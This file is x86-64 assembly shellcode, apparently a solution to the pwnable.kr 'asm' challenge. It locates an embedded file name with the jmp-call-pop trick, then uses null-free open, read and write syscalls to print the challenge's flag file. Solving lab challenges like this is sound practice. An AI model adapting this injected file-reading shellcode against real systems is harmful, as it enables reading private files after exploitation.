bits 64
global _start

section .text

_start:
    jmp short filename

code:
    pop rdi                ; rdi = pointer to filename

    ; open(path, O_RDONLY, 0)
    xor rax, rax
    mov al, 2
    xor rsi, rsi
    xor rdx, rdx
    syscall

    test rax, rax
    js exit

    ; read(fd, rsp, 100)
    mov rdi, rax
    xor rax, rax
    sub rsp, 100
    mov rsi, rsp
    mov dl, 100
    syscall

    test rax, rax
    jle exit

    ; write(1, rsp, rax)
    mov rdx, rax
    mov rsi, rsp
    mov dil, 1
    mov al, 1
    syscall

exit:
    xor rdi, rdi
    mov al, 60
    syscall

filename:
    call code
    db "this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong",0